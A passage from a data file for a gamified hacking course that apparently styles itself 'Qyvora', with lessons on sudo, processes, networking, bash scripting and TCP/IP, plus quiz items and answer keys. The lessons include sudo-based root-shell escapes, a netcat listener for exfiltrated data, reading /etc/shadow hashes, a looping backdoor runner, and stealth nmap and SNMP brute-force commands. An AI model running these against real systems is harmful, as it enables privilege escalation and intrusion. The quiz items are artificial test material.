                `The final step in mastering identity is the \`sudo\` command. It is the bridge between a mere trainee and a full-fledged Qyvora Hacker. Understanding how to audit and abuse sudo configurations is the key to system-wide dominance.

**1. Auditing Your Privileges:**
\`\`\`bash
# The most important command for privilege escalation
sudo -l

# Check if your current sudo token is still active (no password required)
sudo -v
\`\`\`

**2. Running as Other Users:**
Sudo isn't just for root. Use it to move 'laterally' into service accounts.
\`\`\`bash
# Run a command as the 'www-data' user
sudo -u www-data whoami

# Open a shell as a specific user
sudo -u postgres /bin/bash
\`\`\`

**3. SudoEdit: The Safer (and Abusable) Way:**
\`\`\`bash
# Use sudoedit to modify a file without running the editor as root
sudoedit /etc/hosts

# Check which editor sudo is using
echo $EDITOR
\`\`\`

**4. Escaping Restricted Shells:**
Many binaries allowed in sudo can be "tricked" into giving you a shell.
\`\`\`bash
# If 'find' is allowed in sudo, use it to spawn a root shell
sudo find . -exec /bin/sh -p \\; -quit

# If 'vim' is allowed, escape to a shell from inside
sudo vim -c ':!/bin/sh'
\`\`\`

**5. Sudo Environment Preservation:**
\`\`\`bash
# Run a command as root but keep your current environment variables
sudo -E ./my_custom_tool.sh
\`\`\`

**6. Logging & Monitoring Sudo:**
\`\`\`bash
# See the last 50 sudo attempts in the system logs
sudo tail -n 50 /var/log/auth.log | grep sudo
\`\`\`

*Training Insight:* If you see \`(ALL) NOPASSWD: ALL\` in your \`sudo -l\` output, you have already won. You can run any command as root without a password. Train like a hacker, think like an owner.`,
              image: 'step-04.webp',
              quiz: [
                {
                  id: 'bcq-33',
                  question: 'Which command is the most important for auditing your privilege escalation opportunities?',
                  options: [
                    'sudo -l',
                    'sudo -v',
                    'sudo -E',
                    'sudo -u',
                  ],
                  correctIndex: 0,
                  explanation: 'sudo -l lists which commands you can run as root, revealing escalation paths.',
                },
                {
                  id: 'bcq-34',
                  question: "If your sudo -l output shows '(ALL) NOPASSWD: ALL', what does it mean?",
                  options: [
                    'You need a password for every command',
                    'You can run any command as root without a password',
                    'Sudo is disabled',
                    'You are not in the sudo group',
                  ],
                  correctIndex: 1,
                  explanation: '(ALL) NOPASSWD: ALL means you can run any command as root with no password.',
                },
              ],
            },
          ],
        },
        {
          id: 'room3',
          title: 'Processes & Networking',
          overview:
            "A system is a living organism, constantly exchanging data and running background tasks. To train like a hacker is to understand the heartbeat of the machine. In this room, you will learn to monitor every process and every open door in the target environment, identifying targets and evading detection.",
          estimatedMinutes: 35,
          steps: [
            {
              title: 'Monitoring the Heartbeat (Processes)',
              instruction:
                `Every program on Linux is a process. As an Qyvora Hacker, you must know how to spot unusual activity, identify service accounts, and even manipulate running programs to your advantage.

**1. Deep Process Inspection:**
\`\`\`bash
# List all processes with full command lines (Spot hidden flags!)
ps auxww

# Show only processes owned by 'root'
ps -u root

# Show the process hierarchy (Find the 'parent' of a suspicious task)
ps -ef --forest
\`\`\`

**2. Real-Time System Surveillance:**
\`\`\`bash
# Interactive monitor (Sort by Memory: press 'M', CPU: press 'P')
top -b -n 1 | head -n 20

# Check for 'Zombie' processes (Programs that failed to die)
ps aux | awk '$8=="Z"'
\`\`\`

**3. Investigating Process Files:**
Linux treats everything as a file. You can look directly at a process's memory and settings in \`/proc\`.
\`\`\`bash
# See the exact command that started process 1234
cat /proc/1234/cmdline | tr '\0' ' '

# See the environment variables of a running process
sudo cat /proc/1234/environ | tr '\0' '\n'

# List all files currently opened by a process (Requires root)
sudo lsof -p 1234
\`\`\`

**4. Performance & Resource Auditing:**
\`\`\`bash
# See how much memory is free on the target system
free -ht

# Check disk usage (Find where the large logs are hidden)
df -h
\`\`\`

**5. Intermediate Process Control:**
\`\`\`bash
# Change the priority of a running process (Make your tool run faster!)
sudo renice -n -10 -p 1234

# Trace the system calls of a process (See what it's REALLY doing)
sudo strace -p 1234 2>&1 | head -n 20
\`\`\`

**6. Finding Processes by Name or Port:**
\`\`\`bash
# Find the PID of the web server
pgrep -a apache

# Find which process is using port 80
sudo lsof -i :80
\`\`\`

*Hacker's Insight:* If you see a process running as root from the \`/tmp\` or \`/dev/shm\` directory, it's a major red flag. Qyvora Hackers use these directories to hide their temporary tools.`,
              image: 'step-01.webp',
              quiz: [
                {
                  id: 'bcq-35',
                  question: 'Which command shows all processes with full command lines?',
                  options: [
                    'ps auxww',
                    'top only',
                    'lsof port 80',
                    'free -ht',
                  ],
                  correctIndex: 0,
                  explanation: 'ps auxww lists every process with the full command line.',
                },
                {
                  id: 'bcq-36',
                  question: 'A process running as root from /tmp or /dev/shm is a red flag because:',
                  options: [
                    'Those are public writable temp directories hackers use to hide tools',
                    'They are encrypted',
                    'They only hold logs',
                    'They are read-only',
                  ],
                  correctIndex: 0,
                  explanation: 'Qyvora hackers use /tmp and /dev/shm to hide temporary tools.',
                },
              ],
            },
            {
              title: 'Mapping the Exposure (Network Ports)',
              instruction:
                `Every open port is a potential entry point into the Qyvora network. Before you can become a hacker, you must learn to map these 'doors' and understand which services are listening for a connection.

**1. Auditing Listening Services:**
\`\`\`bash
# List all listening TCP and UDP ports with process names
sudo ss -tulnp

# Show established connections (Who is talking to this machine right now?)
ss -atn
\`\`\`

**2. Interface & IP Configuration:**
\`\`\`bash
# Show all network interfaces and their IP addresses
ip addr show

# See the system's routing table (Where does the data go?)
ip route show
\`\`\`

**3. Advanced Socket Filtering:**
Intermediate operators use filters to find exactly what they need.
\`\`\`bash
# Show only established HTTPS connections
ss -o state established '( dport = :443 or sport = :443 )'

# Count how many connections are in each state (LISTEN, ESTAB, etc.)
ss -ant | awk '{print $1}' | sort | uniq -c
\`\`\`

**4. Investigating Network Logs:**
\`\`\`bash
# See recent network-related events in the kernel log
dmesg | grep -i "network" | tail -n 20

# Check the ARP cache (See which other machines are on the local network)
ip neighbor show
\`\`\`

**5. DNS Configuration & Resolution:**
\`\`\`bash
# See which DNS servers this target is using
cat /etc/resolv.conf

# Check the local 'Hosts' file for internal Qyvora mappings
cat /etc/hosts
\`\`\`

**6. Legacy Network Tools (Still essential):**
\`\`\`bash
# The classic way to see interface stats
ifconfig -a

# See which ports are open using the older netstat command
netstat -pant
\`\`\`

*Training Task:* Run \`ss -tulnp\`. Can you find any service listening on \`0.0.0.0\`? That means it's open to the entire network. If it's on \`127.0.0.1\`, it's only open to people already on the machine.`,
              image: 'step-02.webp',
              quiz: [
                {
                  id: 'bcq-37',
                  question: 'Which command lists all listening TCP and UDP ports with process names?',
                  options: [
                    'ss -atn',
                    'sudo ss -tulnp',
                    'ip route show',
                    'cat /etc/hosts',
                  ],
                  correctIndex: 1,
                  explanation: 'sudo ss -tulnp shows listening TCP/UDP ports with process names.',
                },
                {
                  id: 'bcq-38',
                  question: 'A service listening on 0.0.0.0 is:',
                  options: [
                    'Open to the entire network',
                    'Only open to the local machine',
                    'Disabled',
                    'Encrypted',
                  ],
                  correctIndex: 0,
                  explanation: '0.0.0.0 means the service accepts connections from the whole network.',
                },
              ],
            },
            {
              title: 'Remote Interaction & Data Transfer',
              instruction:
                `To train like a hacker, you must master the art of moving data between systems. Whether it's exfiltrating a database or uploading your custom Qyvora toolkit, these commands are your lifeline.

**1. The Web-Based Extractors:**
\`\`\`bash
# Download a tool from a remote server
wget http://<remote_server_ip>/tools/linpeas.sh -O /tmp/linpeas.sh

# Fetch the headers of a target site to identify the server
curl -I http://<target_ip>

# Send a custom User-Agent to bypass simple blocks
curl -H "User-Agent: Qyvora-Hacker-Trainee" http://<target_ip>
\`\`\`

**2. Secure Data Transfer (SCP & Rsync):**
\`\`\`bash
# Copy a file from your machine to the target via SSH
scp ./my_tool.py hacker@<target_ip>:/tmp/

# Sync an entire directory (Only copies changed files!)
rsync -avz ./recon_data/ hacker@<target_ip>:~/backup/
\`\`\`

**3. Interacting with Raw Sockets (Netcat):**
Netcat is the "Swiss Army Knife" of every Qyvora Hacker.
\`\`\`bash
# Connect to a web server and manually send a GET request
echo -e "GET / HTTP/1.0\r\n\r\n" | nc -nv <target_ip> 80

# Create a simple listener to receive a file
nc -lvnp 4444 > exfiltrated_data.zip
\`\`\`

**4. Advanced Connectivity Testing:**
\`\`\`bash
# Trace the path to a target using TCP (Bypasses many firewalls)
sudo traceroute -T -p 80 <target_ip>

# Ping a target with a specific packet size (Check for MTU issues)
ping -s 1000 -c 4 <target_ip>
\`\`\`

**5. SSH Port Forwarding (The Pro Move):**
Hackers use SSH to 'tunnel' through firewalls.
\`\`\`bash
# Map a remote database (3306) to your local machine (9000)
ssh -L 9000:localhost:3306 hacker@<target_ip>

# Dynamic SOCKS proxy (Turn your browser into a hacker's tool)
ssh -D 1080 hacker@<target_ip>
\`\`\`

**6. Network Benchmarking & Stress:**
\`\`\`bash
# See how fast you can transfer data to the target
iperf3 -c <target_ip>
\`\`\`

*Experiment:* Use \`curl\` to visit \`http://<remote_server_ip>\`. If it fails, try adding \`-k\` to ignore SSL errors or \`-L\` to follow redirects. Every failure is a lesson in the Qyvora program.`,
              image: 'step-03.webp',
              quiz: [
                {
                  id: 'bcq-39',
                  question: 'Which command maps a remote database port to your local machine to tunnel through a firewall?',
                  options: [
                    'ssh -L 9000:localhost:3306 user@host',
                    'scp file user@host',
                    'rsync -avz dir user@host',
                    'nc -lvnp 4444',
                  ],
                  correctIndex: 0,
                  explanation: 'ssh -L performs local port forwarding to tunnel traffic through SSH.',
                },
                {
                  id: 'bcq-40',
                  question: 'What does netcat (nc) allow you to do in a single command?',
                  options: [
                    'Connect to services, send raw requests, and create listeners for file transfer',
                    'Only ping hosts',
                    'Only scan UDP ports',
                    'Only clone web pages',
                  ],
                  correctIndex: 0,
                  explanation: "Netcat is the 'Swiss Army Knife' for raw socket interaction, listeners, and transfer.",
                },
              ],
            },
            {
              title: 'Mastering Persistence & Background Tasks',
              instruction:
                `A professional Qyvora Hacker never waits for a slow scan to finish. You must learn to multi-task, leaving your tools running in the background while you move on to the next objective. Master the chaos, and you master the system.

**1. Backgrounding & Jobs:**
\`\`\`bash
# Start a long-running scan and immediately move it to the background
./hs_scanner.sh &

# List all your currently running background jobs
jobs -l

# Bring job #1 back to the foreground
fg %1
\`\`\`

**2. Surviving Terminal Closure:**
If your connection drops, your tools shouldn't stop.
\`\`\`bash
# Run a command that will keep going even if you log out
nohup ./long_recon.sh &

# Use 'disown' to remove a job from the shell's control
./tool.sh &
disown
\`\`\`

**3. The Power of Tmux (Terminal Multiplexing):**
Tmux is the preferred environment for every Qyvora Hacker.
\`\`\`bash
# Start a new named session
tmux new -s hs_engagement

# List all active sessions
tmux ls

# Re-attach to a session after your connection was interrupted
tmux attach -t hs_engagement
\`\`\`

**4. Managing Unresponsive Tasks:**
\`\`\`bash
# Send the 'SIGTERM' (15) signal for a graceful exit
kill -15 1234

# Send the 'SIGKILL' (9) signal to force an immediate stop
kill -9 1234

# Kill all processes matching a specific name
pkill -f "hs_tool"
\`\`\`

**5. Scheduling Tasks (Crontab):**
Automate your persistence or recurring recon tasks.
\`\`\`bash
# List your current scheduled tasks
crontab -l

# Edit your tasks (e.g., run a script every midnight)
# 0 0 * * * /home/hacker/daily_recon.sh
crontab -e
\`\`\`

**6. Systemd: The Ultimate Persistence:**
Intermediate operators create 'services' to ensure their tools restart on reboot.
\`\`\`bash
# See all active system services
systemctl list-units --type=service

# Check the status of a specific service
systemctl status sshd
\`\`\`

*Hacker Tip:* Use \`Ctrl+Z\` to temporarily pause a running program, then type \`bg\` to keep it running in the background. You've just learned to multitask like a true Qyvora Hacker.`,
              image: 'step-04.webp',
              quiz: [
                {
                  id: 'bcq-41',
                  question: 'Which command runs a tool that keeps going even after you log out?',
                  options: [
                    'nohup ./tool.sh &',
                    'fg %1',
                    'jobs -l',
                    'kill -15 1234',
                  ],
                  correctIndex: 0,
                  explanation: 'nohup runs a command immune to hangup so it survives logout.',
                },
                {
                  id: 'bcq-42',
                  question: 'Which signal forces an immediate, ungraceful stop of a process?',
                  options: [
                    'SIGTERM (15)',
                    'SIGKILL (9)',
                    'SIGINT (2)',
                    'SIGUSR1 (10)',
                  ],
                  correctIndex: 1,
                  explanation: 'SIGKILL (kill -9) forces an immediate stop that cannot be caught or ignored.',
                },
              ],
            },
          ],
        },
        {
          id: 'room4',
          title: 'Scripting Fundamentals',
          overview:
            "A hacker who cannot script is like a soldier who cannot aim. Automation is what separates the average user from the Qyvora elite. In this room, you will learn to build your own custom tools, automating the boring tasks so you can focus on the critical breakthroughs. Train like a hacker, automate like a pro.",
          estimatedMinutes: 40,
          steps: [
            {
              title: 'Hacker Automation: The First Script',
              instruction:
                `Every Qyvora toolkit started with a single script. Bash scripting allows you to chain commands together, creating a powerful multiplier for your efforts. As you become a hacker, you'll realize that consistency is key, and scripts provide exactly that.

**1. The Foundation (Shebang & Permissions):**
Every script must start with a 'Shebang' to tell Linux which interpreter to use.
\`\`\`bash
# Create the file
touch recon.sh

# The standard Shebang line
echo "#!/bin/bash" > recon.sh

# Make it executable (Essential Qyvora step)
chmod +x recon.sh
\`\`\`

**2. Standard Streams & Redirection:**
Intermediate scripts handle data by redirecting output and errors.
\`\`\`bash
# Save output to a file, ignore errors
./my_tool.sh > output.log 2>/dev/null

# Append output to an existing file
echo "New Target: <target_ip>" >> targets.txt

# Pipe one script's output into another
./get_ips.sh | ./scan_ips.sh
\`\`\`

**3. Using Comments & Echo for Clarity:**
Professional scripts are well-documented so your team can use them.
\`\`\`bash
#!/bin/bash
# Qyvora Recon Script v1.0
# Author: Trainee-Hacker

echo "[*] Starting Qyvora System Report..."
echo "------------------------------------"
\`\`\`

**4. Capturing Command Output:**
Use 'Command Substitution' to store results in variables.
\`\`\`bash
# Capture the current kernel version
KERNEL=$(uname -r)
echo "Target Kernel: $KERNEL"

# Capture the current user's UID
MY_UID=$(id -u)
echo "Operating as UID: $MY_UID"
\`\`\`

**5. Shell Safety & Error Handling:**
\`\`\`bash
# Exit the script immediately if any command fails
set -e

# Treat unset variables as an error
set -u

# Print commands before executing them (Great for debugging)
set -x
\`\`\`

**6. Basic Functions (Intermediate):**
\`\`\`bash
# Define a reusable function for logging
log_action() {
    echo "[$(date +%T)] $1"
}

# Call the function
log_action "Scanning target: <target_ip>"
\`\`\`

*Self-Check:* Create a script that prints "Training to be an Qyvora Hacker" and saves it to a file named \`goal.txt\`. Use the commands you've learned to make it executable and run it.`,
              image: 'step-01.webp',
              quiz: [
                {
                  id: 'bcq-43',
                  question: "What is the purpose of the 'Shebang' line (#!/bin/bash) at the top of a script?",
                  options: [
                    'It tells Linux which interpreter to use',
                    'It makes the file executable',
                    'It comments out the code',
                    'It sets the file permissions',
                  ],
                  correctIndex: 0,
                  explanation: 'The shebang tells the system which interpreter to run the script with.',
                },
                {
                  id: 'bcq-44',
                  question: 'Which command substitution captures the kernel version into a variable?',
                  options: [
                    'KERNEL=$(uname -r)',
                    'KERNEL=uname -r',
                    'echo uname -r',
                    'read KERNEL',
                  ],
                  correctIndex: 0,
                  explanation: '$(uname -r) captures the output of uname -r into the KERNEL variable.',
                },
              ],
            },
            {
              title: 'Variables & Intelligent Tooling',
              instruction:
                `To become a hacker, your tools must be smart. By using variables and user input, you can create scripts that adapt to any environment. In the field, we don't hardcode targets; we build flexible instruments of discovery.

**1. Variable Manipulation:**
\`\`\`bash
# Store the target IP
TARGET_IP="<target_ip>"

# Use the variable in a command
ping -c 1 $TARGET_IP

# Read input from the user during execution
echo -n "Enter Qyvora Access Code: "
read -s CODE  # -s hides the input (perfect for passwords!)
\`\`\`

**2. Script Arguments (CLI Power):**
Pass data to your script when you start it.
\`\`\`bash
# $1 is the first argument, $2 is the second
echo "Target: $1"
echo "Port: $2"

# Check if an argument was provided
if [ -z "$1" ]; then
    echo "Usage: $0 <target_ip>"
    exit 1
fi
\`\`\`

**3. Environment & Default Values:**
\`\`\`bash
# Use a default value if the variable is empty
TARGET="$\{1:-<target_ip>}"
echo "Scanning $TARGET"

# Access environment variables from within your script
echo "Home directory: $HOME"
\`\`\`

**4. Reading from Files (Massive Scaling):**
\`\`\`bash
# Read a target list line by line
while read -r TARGET; do
    echo "[*] Testing $TARGET..."
done < targets.txt
\`\`\`

**5. Arithmetic & Counting:**
\`\`\`bash
# Simple addition in bash
PORT_COUNT=0
PORT_COUNT=$((PORT_COUNT + 1))

# Complex calculations using 'bc'
echo "scale=2; 100 / 3" | bc
\`\`\`

**6. String Slicing & Modification:**
\`\`\`bash
# Extract the first 3 characters of a string
HANDLE="HackerTrainee"
echo "Prefix: $\{HANDLE:0:3}"

# Replace text within a variable
STAGED_PATH="/tmp/hs_tool"
echo "New Path: $\{STAGED_PATH/tmp/dev/shm}"
\`\`\`

*Training Task:* Write a script that takes a username as an argument and checks if they exist in \`/etc/passwd\`. If they do, print "Target found in Qyvora database."`,
              image: 'step-02.webp',
              quiz: [
                {
                  id: 'bcq-45',
                  question: 'In a bash script, what is $1?',
                  options: [
                    'The script name',
                    'The first command-line argument passed to the script',
                    'A built-in variable for the current date',
                    'The exit code',
                  ],
                  correctIndex: 1,
                  explanation: '$1 is the first argument passed to the script.',
                },
                {
                  id: 'bcq-46',
                  question: 'Which command reads input from the user and hides what they type (perfect for passwords)?',
                  options: [
                    'read CODE',
                    'read -s CODE',
                    'echo $CODE',
                    'cat CODE',
                  ],
                  correctIndex: 1,
                  explanation: 'read -s silently reads input, hiding passwords from the screen.',
                },
              ],
            },
            {
              title: 'Loops: The Multiplier of Effort',
              instruction:
                `Loops are the engine of automation. Why scan one IP when you can scan a thousand? As an Qyvora Hacker, you will use loops to perform mass enumeration, brute-forcing, and data harvesting across entire networks.

**1. The 'For' Loop Mastery:**
\`\`\`bash
# Loop through a known list of Qyvora servers
for HOST in <target_ip_1> <target_ip_2> <api_internal>; do
    echo "Pinging $HOST..."
    nc -zv $HOST 80 2>&1 | grep "open"
done

# Loop through a numeric range (1 to 254)
for i in {1..254}; do
    echo "<target_prefix>.$i" >> subnet_map.txt
done
\`\`\`

**2. The 'While' Loop (Continuous Monitoring):**
\`\`\`bash
# Monitor for a specific file to appear (Persistence check)
while [ ! -f /tmp/hacker_ready ]; do
    echo "Waiting for signal..."
    sleep 5
done
\`\`\`

**3. Processing Command Output in Loops:**
\`\`\`bash
# Loop through every .log file in /var/log
for LOG in $(ls /var/log/*.log); do
    echo "Searching $LOG for 'password'..."
    grep -i "password" "$LOG" 2>/dev/null
done
\`\`\`

**4. Nested Loops (Grid Scanning):**
\`\`\`bash
# Scan a grid of IPs and Ports
for IP in <target_prefix>.{1..5}; do
    for PORT in 22 80 443; do
        echo "Testing $IP:$PORT"
    done
done
\`\`\`

**5. Loop Control (Break & Continue):**
\`\`\`bash
# Stop a loop early if we find what we need
for PASS in $(cat wordlist.txt); do
    if [ "$PASS" == "qyvora123" ]; then
        echo "[!] Found the secret key!"
        break
    fi
done
\`\`\`

**6. Infinite Loops for Persistence:**
\`\`\`bash
# Run a tool forever (restarts if it crashes)
while true; do
    ./hs_backdoor.sh
    sleep 60
done
\`\`\`

*Challenge:* Create a loop that prints the numbers 10 down to 1, followed by "LIFTOFF - You are now an Qyvora Hacker!"`,
              image: 'step-03.webp',
              quiz: [
                {
                  id: 'bcq-47',
                  question: 'Which statement immediately stops an endless loop once a condition is met?',
                  options: [
                    'continue',
                    'break',
                    'return',
                    'exit 0',
                  ],
                  correctIndex: 1,
                  explanation: 'break exits the loop early, e.g. once the correct password is found.',
                },
                {
                  id: 'bcq-48',
                  question: 'What does the {1..254} brace range do in a for loop?',
                  options: [
                    'Loops through the numbers 1 to 254',
                    'Creates 254 new files',
                    'Pings the same IP 254 times',
                    'Runs 254 parallel scans',
                  ],
                  correctIndex: 0,
                  explanation: '{1..254} iterates the numbers 1 through 254, used for subnet scans.',
                },
              ],
            },
            {
              title: 'Conditionals & The Logic of Discovery',
              instruction:
                `Intelligence is the ability to make choices. Conditionals allow your scripts to react to the system's defenses. To become a hacker is to understand the logic of the target, finding the 'If' that leads to root.

**1. The 'If/Then' Architecture:**
\`\`\`bash
# Check if you are running as root
if [ $(id -u) -eq 0 ]; then
    echo "[!] WARNING: Running with full Qyvora privileges!"
else
    echo "[*] Standard trainee access."
fi
\`\`\`

**2. Logical Operators (AND / OR):**
\`\`\`bash
# Check if two conditions are true
if [ -f "/etc/shadow" ] && [ -r "/etc/shadow" ]; then
    echo "[+] The vault is open! Reading hashes..."
fi

# Use || (OR) for fallback options
ping -c 1 $TARGET || echo "[-] Target is unreachable!"
\`\`\`

**3. Case Statements (Clean Multi-Choice):**
\`\`\`bash
# Handle multiple different scan types
case "$1" in
    "fast") nmap -F "$TARGET" ;;
    "deep") nmap -p- -A "$TARGET" ;;
    "stealth") nmap -sS -T2 "$TARGET" ;;
    *) echo "Usage: $0 {fast|deep|stealth}" ;;
esac
\`\`\`

**4. Advanced File Checks:**
\`\`\`bash
# Is it a directory? Is it writable? Is it newer than our last report?
if [ -d "/tmp/hs_recon" ] && [ -w "/tmp/hs_recon" ]; then
    cp report.txt /tmp/hs_recon/
fi
\`\`\`

**5. Handling Command Success/Failure:**
\`\`\`bash
# The 'Exit Code' ($?) tells you if the last command worked
grep "root" /etc/passwd > /dev/null
if [ $? -eq 0 ]; then
    echo "Root account confirmed."
fi
\`\`\`

**6. Combining Logic into a 'Smart Scanner':**
\`\`\`bash
#!/bin/bash
# Qyvora Smart Port Checker
TARGET="$\{1:-localhost}"
PORT="$\{2:-80}"

if nc -zw1 "$TARGET" "$PORT" 2>/dev/null; then
    echo "[!] Port $PORT is OPEN on $TARGET"
    # If open, try to grab the banner
    timeout 2 nc -nv "$TARGET" "$PORT" | head -n 1
else
    echo "[-] Port $PORT is closed."
fi
\`\`\`

*Final Training Project:* Combine everything you've learned into a single script. It should take an IP as an argument, check if it's alive, scan 3 common ports, and save the results to a file named \`recon_report.txt\`. You are now ready to graduate from Linux Foundations.`,
              image: 'step-04.webp',
              quiz: [
                {
                  id: 'bcq-49',
                  question: 'Which logical operator requires BOTH conditions to be true?',
                  options: [
                    '&& (AND)',
                    '|| (OR)',
                    '! (NOT)',
                    '== (equals)',
                  ],
                  correctIndex: 0,
                  explanation: '&& (AND) requires both conditions to be true.',
                },
                {
                  id: 'bcq-50',
                  question: 'What does the $? variable hold after a command runs?',
                  options: [
                    'The exit code of the last command',
                    'The PID of the last command',
                    'The last argument',
                    'The current user',
                  ],
                  correctIndex: 0,
                  explanation: '$? stores the exit code, letting you check if the previous command succeeded.',
                },
              ],
            },
          ],
        },
      ],
    },

    // ── PHASE 3: NETWORKING (moduleId: 3, 4 rooms) ──────────────────────────
    {
      id: 'phase3',
      title: 'Networking',
      codename: 'PHASE 3',
      color: PHASE_COLORS.phase3,
      rooms: [
        {
          id: 'room1',
          title: 'TCP/IP & OSI Model',
          overview:
            "Every attack and defense in the Qyvora arsenal starts with a fundamental truth: data must move. To become an elite operative, you must look past the screen and see the raw streams of bits traveling through the OSI layers. This room builds the theoretical framework you need to map digital terrain and identify the protocols that underpin everything you will compromise.",
          estimatedMinutes: 35,
          steps: [
            {
              title: 'The OSI Model: A Hacker\'s Map',
              instruction:
                `The OSI (Open Systems Interconnection) model is the conceptual map of the digital battlefield. As an Qyvora Hacker, you don't just 'hack a website'; you target a specific layer of the stack.

**The 7 Layers of Engagement:**

1.  **Layer 7 - Application:** Where the human meets the machine.
    *   *Protocols:* HTTP, DNS, SSH, FTP, SMTP.
    *   *Qyvora Focus:* SQL Injection, XSS, API manipulation.
2.  **Layer 6 - Presentation:** The translator. Manages encryption and formatting.
    *   *Protocols:* SSL/TLS, JPEG, GIF.
    *   *Qyvora Focus:* Downgrade attacks, certificate spoofing.
3.  **Layer 5 - Session:** The coordinator. Manages connections.
    *   *Protocols:* RPC, NetBIOS, Sockets.
    *   *Qyvora Focus:* Session hijacking, token theft.
4.  **Layer 4 - Transport:** The logistics. Manages delivery.
    *   *Protocols:* TCP (Reliable), UDP (Fast).
    *   *Qyvora Focus:* Port scanning, SYN flooding.
5.  **Layer 3 - Network:** The navigator. Manages routing.
    *   *Protocols:* IP, ICMP, IPsec.
    *   *Qyvora Focus:* IP spoofing, ICMP redirect.
6.  **Layer 2 - Data Link:** The neighborhood. Manages local hardware.
    *   *Protocols:* Ethernet, Wi-Fi (802.11).
    *   *Qyvora Focus:* ARP poisoning, MAC flooding.
7.  **Layer 1 - Physical:** The terrain. The cables and radio waves.
    *   *Qyvora Focus:* RF Jamming, hardware implants.

\`\`\`diagram
id: osi-model
caption: Data flows down the stack on send and back up on receive.
\`\`\`

**Command Line Reconnaissance:**
\`\`\`bash
# Check your local routing table (Layer 3)
ip route show

# See the ARP cache (Layer 2 mapping of IPs to MAC addresses)
ip neighbor show

# Identify your network interface and its capabilities
ethtool eth0
\`\`\`

**Deep Dive:**
\`\`\`bash
# See which protocols are currently active on your machine
cat /etc/protocols | head -n 20

# Identify the MTU (Maximum Transmission Unit) for your packets
ip link show eth0 | grep mtu
\`\`\`

*Operative Memory Aid:* **"Please Do Not Throw Sausage Pizza Away"** (Physical to Application). Train your mind to identify which layer a tool is operating on before you run it.`,
              image: 'step-01.webp',
              quiz: [
                {
                  id: 'bcq-51',
                  question: 'At which OSI layer do protocols like HTTP, DNS, SSH, and FTP live?',
                  options: [
                    'Layer 7 - Application',
                    'Layer 4 - Transport',
                    'Layer 3 - Network',
                    'Layer 2 - Data Link',
                  ],
                  correctIndex: 0,
                  explanation: 'HTTP, DNS, SSH, FTP and SMTP operate at Layer 7 (Application).',
                },
                {
                  id: 'bcq-52',
                  question: 'Which OSI layer is where you would perform ARP poisoning and MAC flooding?',
                  options: [
                    'Layer 1 - Physical',
                    'Layer 2 - Data Link',
                    'Layer 5 - Session',
                    'Layer 6 - Presentation',
                  ],
                  correctIndex: 1,
                  explanation: 'ARP poisoning and MAC flooding target Layer 2 (Data Link).',
                },
              ],
            },
            {
              title: 'The TCP Three-Way Handshake',
              instruction:
                `TCP (Transmission Control Protocol) is the "connection-oriented" standard. Before an Qyvora operative can extract data, they must understand the 'handshake', the formal greeting between two systems.

**The Sequence of Trust:**
1.  **SYN (Synchronize):** "Hello, I want to talk."
2.  **SYN-ACK (Sync-Acknowledge):** "I hear you, let's talk."
3.  **ACK (Acknowledge):** "Great, let's begin."

\`\`\`diagram
id: tcp-three-way-handshake
caption: SYN → SYN-ACK → ACK must complete before any data flows.
\`\`\`

**Scanning with Precision:**
\`\`\`bash
# SYN Stealth Scan (-sS): Half-open scan. Fast and less detectable.
sudo nmap -sS -T4 <target_ip>

# Connect Scan (-sT): Completes the full handshake. Use when you lack root.
nmap -sT <target_ip>

# ACK Scan (-sA): Map out firewall rules (Check if ports are filtered)
sudo nmap -sA <target_ip>
\`\`\`

**Advanced Packet Manipulation:**
\`\`\`bash
# Xmas Scan (-sX): Sets FIN, PSH, and URG flags (Lights up like a Christmas tree)
sudo nmap -sX <target_ip>

# Null Scan (-sN): Sends a packet with NO flags set. Confuses older systems.
sudo nmap -sN <target_ip>

# Idle Scan (-sI): Uses a 'Zombie' host to hide your IP completely.
# sudo nmap -sI <zombie_ip> <target_ip>
\`\`\`

**Watching the Handshake:**
\`\`\`bash
# Monitor raw TCP flags in real-time (Watch the SYN/ACK dance)
sudo tcpdump -i any 'tcp[tcpflags] & (tcp-syn|tcp-ack) != 0'

# Identify the sequence numbers used to establish state
sudo tcpdump -ni any -vvv port 80
\`\`\`

*Hacker's Note:* The \`RST\` (Reset) flag is the "Hang up" signal. If you receive a \`RST\` immediately after a \`SYN\`, the port is closed. If you receive a \`SYN-ACK\`, the door is open.`,
              image: 'step-02.webp',
              quiz: [
                {
                  id: 'bcq-53',
                  question: 'What is the correct sequence of the TCP three-way handshake?',
                  options: [
                    'SYN, SYN-ACK, ACK',
                    'ACK, SYN, FIN',
                    'SYN, ACK, SYN',
                    'FIN, ACK, RST',
                  ],
                  correctIndex: 0,
                  explanation: 'The handshake is SYN, SYN-ACK, then ACK.',
                },
                {
                  id: 'bcq-54',
                  question: 'If you send a SYN and receive a RST immediately, what does that indicate?',
                  options: [
                    'The port is closed',
                    'The port is open',
                    'The port is filtered by a firewall',
                    'The connection is encrypted',
                  ],
                  correctIndex: 0,
                  explanation: 'A RST immediately after SYN means the port is closed.',
                },
              ],
            },
            {
              title: 'TCP vs UDP: Reliability vs Speed',
              instruction:
                `In the Qyvora training program, you must choose the right tool for the job. TCP is a certified letter (guaranteed delivery); UDP is a postcard (shout it out and hope they hear).

**Common Service Ports:**
*   **TCP:** 22 (SSH), 80 (HTTP), 443 (HTTPS), 445 (SMB), 3389 (RDP).
*   **UDP:** 53 (DNS), 67/68 (DHCP), 123 (NTP), 161 (SNMP).

**Interrogating UDP Services:**
UDP doesn't use a handshake, making it harder to scan accurately.
\`\`\`bash
# Standard UDP scan (Slow, as it waits for timeouts)
sudo nmap -sU <target_ip>

# Scan the top 100 most common UDP ports
sudo nmap -sU --top-ports 100 <target_ip>

# Use version detection on UDP ports (-sV)
sudo nmap -sU -sV -p 53,161 <target_ip>
\`\`\`

**Advanced UDP Recon:**
\`\`\`bash
# Query SNMP community strings (The 'keys' to network devices)
onesixtyone -c /usr/share/wordlists/metasploit/snmp_default_pass.txt <target_ip>

# Enumerate detailed system info via SNMP
snmp-check <target_ip>

# Test if a UDP port is responsive with netcat
nc -zvu <target_ip> 53
\`\`\`

**Protocol Analysis:**
\`\`\`bash
# See which UDP sockets are currently open on your system
ss -ulnp

# Monitor UDP traffic for a specific service (e.g., DNS)
sudo tcpdump -i any udp port 53
\`\`\`

*Operative Insight:* Attackers target UDP because it is often overlooked by firewalls and rarely requires complex authentication. If a server is 'quiet' on TCP, check the UDP side.`,
              image: 'step-03.webp',
              quiz: [
                {
                  id: 'bcq-55',
                  question: 'Which protocol is connection-oriented and guarantees reliable delivery?',
                  options: [
                    'TCP',
                    'UDP',
                    'ICMP',
                    'ARP',
                  ],
